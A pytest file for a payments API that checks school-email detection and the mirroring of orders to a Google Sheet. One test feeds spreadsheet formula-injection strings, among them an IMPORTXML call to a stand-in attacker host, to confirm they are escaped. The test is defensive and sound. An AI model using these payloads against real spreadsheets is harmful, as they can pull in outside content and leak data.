# apps/api/tests/test_student_email.py
"""School-email helper (kept for a possible future Student price) and Google Sheet mirroring of orders.

The Student price and its OTP endpoints were withdrawn on 2026-12-02; services/student_email.py stays unused.
"""

from __future__ import annotations

from collections.abc import Iterator
from types import SimpleNamespace
from typing import Any

import psycopg
import pytest

from app.core.config import libpq_url
from app.services import sheets, student_email

from .test_payments import BANKS, FORM


@pytest.fixture
def db(database_url: str, seeded: dict[str, Any]) -> Iterator[Any]:
    with psycopg.connect(libpq_url(database_url), autocommit=True) as conn:
        conn.execute("DELETE FROM payment_orders")
        yield conn
        conn.execute("DELETE FROM payment_orders")


@pytest.fixture
def banks_on(monkeypatch: pytest.MonkeyPatch, settings: Any) -> None:
    monkeypatch.setattr(settings, "payment_banks", BANKS)


@pytest.mark.parametrize("email", ["sv@hcmus.edu.vn", "a@fpt.edu.vn", "x@mit.edu", "z@ox.ac.uk"])
def test_school_emails(email: str) -> None:
    assert student_email.is_school_email(email)


@pytest.mark.parametrize("email", ["an@gmail.com", "an@education.com", "an@edu.example.com", "nope"])
def test_not_school_emails(email: str) -> None:
    assert not student_email.is_school_email(email)


def test_student_otp_endpoints_are_gone(client: Any) -> None:
    assert client.post("/api/payments/student-email/otp", json={"email": "sv@hcmus.edu.vn"}).status_code in (404, 405)


def _order(**over: Any) -> SimpleNamespace:
    base = dict(
        code="LYDABC234", created_at=None, status="pending", audience="individual", months=3, amount=499_000,
        bank_code="MB", buyer_name="An", buyer_email="an@example.com", buyer_phone="0901234567",
        buyer_occupation="Sinh viên", buyer_goal="Đi thực tập", student_proof=None,
        transferred_at=None, decided_at=None, note=None,
    )
    return SimpleNamespace(**{**base, **over})


def test_sheet_payload_has_the_form_fields() -> None:
    data = sheets.payload("created", _order(), SimpleNamespace(email="acc@example.com"), "s3cret")  # type: ignore[arg-type]
    assert data["secret"] == "s3cret" and data["event"] == "created" and data["goal"] == "Đi thực tập"
    assert data["account_email"] == "acc@example.com" and data["phone"] == "0901234567"


@pytest.mark.parametrize("evil", ["=IMPORTXML(\"https://evil.example\",\"//a\")", "+1+1", "-2+3", "@SUM(A1)", "\t=1"])
def test_sheet_payload_blocks_formula_injection(evil: str) -> None:
    data = sheets.payload("created", _order(buyer_name=evil, buyer_goal=evil, buyer_occupation=evil), None, None)  # type: ignore[arg-type]
    for key in ("full_name", "goal", "occupation"):
        assert data[key] == "'" + evil, key


def test_order_events_are_pushed_to_the_sheet(
    client: Any, db: Any, banks_on: None, settings: Any, monkeypatch: pytest.MonkeyPatch
) -> None:
    pushed: list[dict[str, Any]] = []

    async def fake_push(_settings: Any, data: dict[str, Any]) -> None:
        pushed.append(data)

    monkeypatch.setattr(settings, "google_sheet_webhook_url", "https://script.google.com/macros/s/test/exec")
    monkeypatch.setattr(settings, "google_sheet_secret", "s3cret")
    monkeypatch.setattr(sheets, "push", fake_push)
    order = client.post("/api/payments/orders", json={"audience": "individual", "months": 1, "bank_code": "ACB", **FORM}).json()
    client.post(f"/api/payments/orders/{order['code']}/transferred")
    assert [p["event"] for p in pushed] == ["created", "transferred"]
    assert pushed[0]["code"] == order["code"] and pushed[0]["goal"] == FORM["goal"] and pushed[0]["secret"] == "s3cret"
    assert pushed[1]["status"] == "transferred"


def test_no_sheet_url_no_push(client: Any, db: Any, banks_on: None, settings: Any, monkeypatch: pytest.MonkeyPatch) -> None:
    called: list[Any] = []

    async def fake_push(*args: Any) -> None:
        called.append(args)

    monkeypatch.setattr(settings, "google_sheet_webhook_url", None)
    monkeypatch.setattr(sheets, "push", fake_push)
    client.post("/api/payments/orders", json={"audience": "individual", "months": 1, "bank_code": "ACB", **FORM})
    assert called == []
